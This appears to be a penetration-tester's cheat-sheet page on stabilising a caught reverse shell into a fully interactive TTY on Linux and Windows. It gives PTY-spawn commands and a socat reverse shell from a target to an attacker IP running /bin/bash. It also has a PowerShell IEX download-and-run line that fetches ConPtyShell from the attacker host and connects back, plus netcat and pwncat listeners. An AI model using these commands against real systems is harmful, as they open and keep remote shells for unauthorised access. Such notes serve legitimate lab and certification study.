# 🔧 TTY Upgrade & Shell Stabilization
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ SHELLS_HUB]]  ·  [[🔄 00_Shell_Workflow]]

> [!TLDR]
> **WHEN:** You caught a dumb shell that has no arrows, no tab-complete, and dies on `Ctrl+C`, `vim`, `ssh`, `su`, or `mysql`.
> **FLOW:** SPAWN PTY → background → `stty raw -echo` → `fg` → set `TERM`/size
> **GOAL:** A fully-interactive TTY so post-ex tools behave and a stray `Ctrl+C` doesn't kill your foothold.

> [!CAUTION] Do this BEFORE anything interactive
> Running `su`, `ssh`, `sudo`, `vi`, or `mysql` in a dumb shell will hang or drop it. Stabilize first — always.

---

# 🐧 01 — LINUX: THE CLASSIC 4-STEP
```bash
# 1) In the dumb shell — spawn a PTY (use whichever exists)
python3 -c 'import pty;pty.spawn("/bin/bash")'
#   alts: python -c '...'  |  script -qc /bin/bash /dev/null  |  /usr/bin/script -qc /bin/bash /dev/null
```
```bash
# 2) Background it
Ctrl+Z
```
```bash
# 3) On YOUR Kali — hand the raw terminal to the remote shell
stty raw -echo; fg
#   (press Enter once or twice after 'fg')
```
```bash
# 4) Back in the shell — fix the environment
export TERM=xterm-256color
export SHELL=bash
```

> [!CHECK] Did it work?
> Arrow keys recall history, `Tab` completes, `Ctrl+C` cancels a command **without** killing the shell, and `clear`/`vim` render correctly.

> [!WARNING] Match the window size or `vim`/`less` wrap badly
> On Kali **before** upgrading: `stty size` → note `rows cols`. In the shell after step 4:
> ```bash
> stty rows 38 cols 116        # use YOUR numbers
> ```

> [!FAILURE] If `stty raw -echo; fg` leaves your terminal broken
> After you exit the shell, your Kali terminal may be mangled (no echo). Fix it:
> ```bash
> reset        # or:  stty sane
> ```

---

# 🔌 02 — SOCAT: FULLY-INTERACTIVE FROM THE START
> [!WHEN] You can drop/transfer `socat` to the target — skips the whole dance.
```bash
# Kali listener
socat file:`tty`,raw,echo=0 tcp-listen:443
# Target
socat TCP:10.10.14.1:443 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
```

---

# 🤖 03 — PWNCAT / AUTO-STABILIZERS
```bash
pwncat-cs -lp 443        # catches AND auto-upgrades the PTY, adds up/download
```

---

# 🪟 04 — WINDOWS: A REAL PTY
> [!WHEN] Your Windows callback is a half-broken `cmd` with no proper console
```powershell
# ConPtyShell — turns a dumb shell into a true interactive console
# Kali:  stty raw -echo; (stty size)   then  nc -lvnp 443
IEX(IWR -UseBasicParsing http://10.10.14.1/Invoke-ConPtyShell.ps1);Invoke-ConPtyShell 10.10.14.1 443
```
> [!tip] Or just pivot to WinRM/RDP
> If you have creds, a stable session via [[💻 14_WinRM]] (evil-winrm) or RDP beats babysitting a netcat shell.

---

## 🔗 Related
- 🐉 Get the shell first → [[🐉 01_Reverse_Shell_Cheatsheet]]  ·  🪟 [[🪟 04_Windows_Shells]]
- ➡️ Now escalate → [[🗂️ LINPE_HUB]] · [[🗂️ WINPE_HUB]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ SHELLS_HUB]] · [[🔄 00_Shell_Workflow]]
